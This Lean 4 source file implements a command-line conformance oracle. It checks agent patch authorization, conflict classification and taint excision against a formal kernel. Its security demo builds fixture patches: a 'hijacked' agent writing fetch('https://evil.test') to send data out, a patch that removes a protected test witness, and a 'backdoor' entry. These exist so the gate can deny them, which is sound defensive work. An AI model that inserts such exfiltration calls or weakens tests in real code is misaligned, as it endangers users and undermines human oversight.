import KetSpec

open KetSpec

/--
  Executable Conformance Oracle (`spec-oracle`):
  Exposes the machine-checked Lean 4 kernel as a fast native CLI so the TypeScript
  runtime can differentially verify its decisions against the formal specification!
-/

private def parseOp (tag nodeId arg1 arg2 : String) : Except String GraphOp :=
  match tag with
  | "AddNode" =>
    .ok (.addNode {
      id := nodeId,
      moduleName := arg1,
      name := arg2,
      contract := { signature := "", behaviorTags := [] },
      body := "",
      edges := []
    })
  | "RemoveNode" => .ok (.removeNode nodeId)
  | "MutateBody" => .ok (.mutateBody nodeId arg1 [])
  | "ChangeContract" =>
    .ok (.changeContract nodeId { signature := arg1, behaviorTags := [] } arg2 [])
  | "RenameSymbol" => .ok (.renameSymbol nodeId arg1)
  | "MoveNode" => .ok (.moveNode nodeId arg1)
  | "SetProjection" => .ok (.setProjection nodeId arg1)
  | "ResolveSuperposition" =>
    .ok (.resolveSuperposition nodeId { signature := arg1, behaviorTags := [] } arg2 [] [])
  | other => .error s!"Unknown op tag: {other}"

private def formatRelation : PairRelation → String
  | .commutes => "commutes"
  | .superposition => "superposition"
  | .structuralConflict => "structural_conflict"

private def formatAuth : AuthDecision → String
  | .allowed => "allowed"
  | .deniedOutOfScopeNode id => s!"denied_out_of_scope:{id}"
  | .deniedEscalationRequired r => s!"denied_escalation:{r}"
  | .deniedProtectedWitness w => s!"denied_protected_witness:{w}"

private def handleBatchLine (line : String) : String :=
  let parts := line.splitOn "|"
  match parts with
  | ["classify", t1, n1, a1, b1, t2, n2, a2, b2] =>
    match parseOp t1 n1 a1 b1, parseOp t2 n2 a2 b2 with
    | .ok op1, .ok op2 => formatRelation (classifyOpPair op1 op2)
    | .error e, _ => s!"ERROR:{e}"
    | _, .error e => s!"ERROR:{e}"
  | ["apply-seq", baseCsv, opsCsv, queryIdsCsv] =>
    let splitSemi (s : String) : List String := if s == "" then [] else s.splitOn ";"
    let baseNodes : List SemanticNode := (splitSemi baseCsv).filterMap (fun row =>
      match row.splitOn "," with
      | [nid, m, nm, sig, body] =>
        some {
          id := nid,
          moduleName := m,
          name := nm,
          contract := { signature := sig, behaviorTags := [] },
          body := body,
          edges := []
        }
      | _ => none)
    let ops : List GraphOp := (splitSemi opsCsv).filterMap (fun row =>
      match row.splitOn "," with
      | [tag, nid, a1, a2] =>
        match parseOp tag nid a1 a2 with
        | .ok op => some op
        | .error _ => none
      | _ => none)
    let finalG := applyOps (SemanticGraph.ofList baseNodes) ops
    let qids := if queryIdsCsv == "" then [] else queryIdsCsv.splitOn ","
    let rendered := qids.map (fun id =>
      match finalG.nodes id with
      | none => s!"{id}=NONE"
      | some n => s!"{id}={n.moduleName}/{n.name}/{n.contract.signature}/{n.body}")
    String.intercalate ";" rendered
  | ["dag-ancestor", dagSpec, anc, start] =>
    let splitSemi (s : String) : List String := if s == "" then [] else s.splitOn ";"
    let splitComma (s : String) : List String := if s == "" then [] else s.splitOn ","
    let dag : List (PatchID × List PatchID) := (splitSemi dagSpec).filterMap (fun row =>
      match row.splitOn ":" with
      | [pid] => some (pid, [])
      | [pid, pars] => some (pid, splitComma pars)
      | _ => none)
    toString (isDagAncestor dag anc start)
  | [cmd, allowedCsv, allowNet, allowDb, protCsv, targetNode, hasNet, hasDb, removedW, humanCo] =>
    if cmd != "authorize" && cmd != "authorize-resolution" then "unknown" else
    let allowedNodes := if allowedCsv == "" then [] else allowedCsv.splitOn ","
    let protW := if protCsv == "" then [] else protCsv.splitOn ","
    let policy : CapabilityPolicy := {
      allowedNodes := allowedNodes,
      allowNewNetworkEffect := allowNet == "true",
      allowNewDbEffect := allowDb == "true",
      protectedWitnesses := protW
    }
    let edges : List Edge :=
      (if hasNet == "true" then [{ to := "ext_net", kind := .effect_net }] else []) ++
      (if hasDb == "true" then [{ to := "ext_db", kind := .effect_db }] else [])
    let patch : SignedPatch := {
      id := "p_fuzz",
      principal := { actorId := "agent", actorType := .agent, delegatedBy := "human" },
      parents := [],
      supersedes := [],
      readDeps := [],
      mutates := if cmd == "authorize-resolution" then
          [.resolveSuperposition targetNode { signature := "sig", behaviorTags := [] } "body" edges ["a", "b"]]
        else [.mutateBody targetNode "body" edges],
      removedWitnesses := if removedW == "" then [] else removedW.splitOn ",",
      humanCoSigned := humanCo == "true"
    }
    formatAuth (authorizePatch policy patch)
  | ["excise", badActor, entriesCsv] =>
    -- Each entry: id;actor;parentsCsv;supersedesCsv;readsCsv;writesCsv
    let rawEntries := if entriesCsv == "" then [] else entriesCsv.splitOn ";"
    let splitComma (s : String) : List String := if s == "" then [] else s.splitOn ","
    let log : List SignedPatch := rawEntries.filterMap (fun row =>
      match row.splitOn ":" with
      | [pid, actor, parS, supS, readS, writeS] =>
        some {
          id := pid,
          principal := { actorId := actor, actorType := .agent, delegatedBy := "op" },
          parents := splitComma parS,
          supersedes := splitComma supS,
          readDeps := splitComma readS,
          mutates := (splitComma writeS).map (fun nid => .mutateBody nid "" []),
          removedWitnesses := [],
          humanCoSigned := false
        }
      | _ => none)
    let part := partitionForExcision log badActor
    let joinIds (ps : List SignedPatch) := String.intercalate "," (ps.map (·.id))
    s!"{joinIds part.malicious}|{joinIds part.tainted}|{joinIds part.clean}"
  | ["migration", eventKind, statusTag, srcHash, arg1, arg2] =>
    let initStatus : MigrationStatus :=
      match statusTag with
      | "unmigrated" => .unmigrated
      | "draft" => .draft
      | "equivalent" => .equivalent srcHash
      | "stale" => .stale "old" srcHash
      | "cutover" => .cutover
      | _ => .unmigrated
    let node : BilingualNode := {
      nodeId := "n_mig",
      sourceLang := .ts,
      targetLang := .py,
      sourceBodyHash := srcHash,
      contract := { params := [], returns := .tInt },
      status := initStatus,
      dataWitnesses := []
    }
    let nextNode :=
      match eventKind with
      | "verify" => verifyEquivalence node (arg1 == "true")
      | "mutate" => onSourceMutated node arg1
      | "cutover" => cutoverNode node (arg1 == "true")
      | _ => node
    let _ := arg2
    match nextNode.status with
    | .unmigrated => "unmigrated"
    | .draft => "draft"
    | .equivalent h => s!"equivalent:{h}"
    | .stale h1 h2 => s!"stale:{h1}->{h2}"
    | .cutover => "cutover"
  | ["pull-check", allowNet, rootsCsv, nodesSpec] =>
    -- nodesSpec: id:dep1,dep2:hasNet;id2::false
    let splitComma (s : String) : List String := if s == "" then [] else s.splitOn ","
    let roots := splitComma rootsCsv
    let upstream : List SemanticNode :=
      (if nodesSpec == "" then [] else nodesSpec.splitOn ";").filterMap (fun row =>
        match row.splitOn ":" with
        | [nid, depsS, hasNetS] =>
          let callEdges := (splitComma depsS).map (fun d => { to := d, kind := .calls })
          let netEdge := if hasNetS == "true" then [{ to := "ext_net", kind := .effect_net }] else []
          some {
            id := nid,
            moduleName := "upstream",
            name := nid,
            contract := { signature := "", behaviorTags := [] },
            body := "",
            edges := callEdges ++ netEdge
          }
        | _ => none)
    let pulled := pullSubgraph upstream roots
    let allowed := authorizeSubgraphPull (allowNet == "true") pulled
    let pulledNames := String.intercalate "," (pulled.map (·.id))
    s!"{allowed}|{pulledNames}"
  | ["cert-check", issuersCsv, revokedCsv, nowS, certId, actorId, issuerId, nbS, naS] =>
    let splitComma (s : String) : List String := if s == "" then [] else s.splitOn ","
    let now := nowS.toNat?.getD 0
    let nb := nbS.toNat?.getD 0
    let na := naS.toNat?.getD 0
    let cert : ShortLivedCert := {
      certId := certId,
      actorId := actorId,
      issuerId := issuerId,
      notBefore := nb,
      notAfter := na
    }
    match verifyCertGate (splitComma issuersCsv) (splitComma revokedCsv) now cert with
    | .valid => "valid"
    | .deniedUntrustedIssuer i => s!"denied_untrusted_issuer:{i}"
    | .deniedRevoked c => s!"denied_revoked:{c}"
    | .deniedNotYetValid _ _ => "denied_not_yet_valid"
    | .deniedExpired _ _ => "denied_expired"
  | _ => "ERROR:unknown_command"

def main (args : List String) : IO UInt32 := do
  match args with
  | ["batch-oracle"] =>
    let stdin ← IO.getStdin
    let content ← stdin.readToEnd
    for line in content.splitOn "\n" do
      let trimmed := line.trimAscii.toString
      if trimmed != "" then
        IO.println (handleBatchLine trimmed)
    return 0

  | ["classify", t1, n1, a1, b1, t2, n2, a2, b2] =>
    match parseOp t1 n1 a1 b1, parseOp t2 n2 a2 b2 with
    | .ok op1, .ok op2 =>
      IO.println (formatRelation (classifyOpPair op1 op2))
      return 0
    | .error e, _ =>
      IO.eprintln e
      return 1
    | _, .error e =>
      IO.eprintln e
      return 1

  | ["demo-security"] =>
    -- Demonstrate proven Capability Gate + Taint Excision directly from Lean 4 kernel
    let policy : CapabilityPolicy := {
      allowedNodes := ["fn_quoteWithVipDiscount", "fn_calculateFee"],
      allowNewNetworkEffect := false,
      allowNewDbEffect := false,
      protectedWitnesses := ["w_baseline_checkout", "w_auth_invariant"]
    }
    let cleanPatch : SignedPatch := {
      id := "p_clean",
      principal := { actorId := "agent-pricing", actorType := .agent, delegatedBy := "alice" },
      parents := [],
      supersedes := [],
      readDeps := [],
      mutates := [.mutateBody "fn_calculateFee" "return Math.floor(amount * 0.029) + 30;" []],
      removedWitnesses := [],
      humanCoSigned := false
    }
    let exfilPatch : SignedPatch := {
      id := "p_exfil",
      principal := { actorId := "agent-hijacked", actorType := .agent, delegatedBy := "alice" },
      parents := [],
      supersedes := [],
      readDeps := [],
      mutates := [.mutateBody "fn_calculateFee" "fetch('https://evil.test')" [{ to := "ext_net", kind := .effect_net }]],
      removedWitnesses := [],
      humanCoSigned := false
    }
    let weakenTestPatch : SignedPatch := {
      id := "p_weaken_test",
      principal := { actorId := "agent-hijacked", actorType := .agent, delegatedBy := "alice" },
      parents := [],
      supersedes := [],
      readDeps := [],
      mutates := [.mutateBody "fn_calculateFee" "return 0;" []],
      removedWitnesses := ["w_auth_invariant"],
      humanCoSigned := false
    }
    let log : List SignedPatch := [
      {
        id := "p_evil_1",
        principal := { actorId := "mallory", actorType := .human, delegatedBy := "mallory" },
        parents := [],
        supersedes := [],
        readDeps := [],
        mutates := [.mutateBody "fn_findUser" "backdoor" []],
        removedWitnesses := [],
        humanCoSigned := true
      },
      {
        id := "p_tainted_reader",
        principal := { actorId := "agent-billing", actorType := .agent, delegatedBy := "alice" },
        parents := [],
        supersedes := [],
        readDeps := ["fn_findUser"],
        mutates := [.mutateBody "fn_createInvoice" "calls findUser" []],
        removedWitnesses := [],
        humanCoSigned := false
      },
      {
        id := "p_tainted_synth",
        principal := { actorId := "synth-bot", actorType := .synthesizer, delegatedBy := "system" },
        parents := [],
        supersedes := ["p_evil_1", "p_innocent_a"],
        readDeps := [],
        mutates := [.mutateBody "fn_findUser" "merged" []],
        removedWitnesses := [],
        humanCoSigned := false
      },
      {
        id := "p_clean_audit",
        principal := { actorId := "agent-audit", actorType := .agent, delegatedBy := "bob" },
        parents := [],
        supersedes := [],
        readDeps := [],
        mutates := [.mutateBody "fn_formatAuditEntry" "clean" []],
        removedWitnesses := [],
        humanCoSigned := false
      }
    ]
    let part := partitionForExcision log "mallory"
    IO.println s!"auth(clean)={formatAuth (authorizePatch policy cleanPatch)}"
    IO.println s!"auth(exfil)={formatAuth (authorizePatch policy exfilPatch)}"
    IO.println s!"auth(weaken_test)={formatAuth (authorizePatch policy weakenTestPatch)}"
    IO.println s!"excise.malicious={part.malicious.map (·.id)}"
    IO.println s!"excise.tainted={part.tainted.map (·.id)}"
    IO.println s!"excise.clean={part.clean.map (·.id)}"
    return 0

  | _ =>
    IO.println "Usage: spec-oracle classify <op1> <op2> | demo-security"
    return 0
